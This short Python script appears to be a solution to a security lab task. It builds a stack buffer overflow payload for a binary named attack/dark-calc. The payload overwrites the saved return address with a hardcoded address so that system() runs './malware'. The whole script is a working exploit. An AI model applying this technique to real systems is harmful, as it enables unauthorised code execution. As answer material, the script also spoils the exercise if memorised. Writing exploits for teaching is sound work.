#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

Overflows input()'s expression[16] (gets has no length check).
Layout: 16-byte buffer + 8-byte saved rbp + 8-byte return address.
The return address is replaced with 0x401a6b (eval+148):
    mov $0x6030d0,%edi ; call system@plt
so system(command_buf) runs. input()'s strcpy already copied the
expression into command_buf; the NUL right after ./malware keeps
the command clean. The payload contains no 0x0a byte.
"""
import sys

JUMP_TO_SYSTEM_COMMAND_BUF = 0x401A6B  # eval+148

payload = b"./malware\x00"
payload += b"A" * (24 - len(payload))  # fill expression buffer + saved rbp
payload += JUMP_TO_SYSTEM_COMMAND_BUF.to_bytes(8, "little")

sys.stdout.buffer.write(payload)
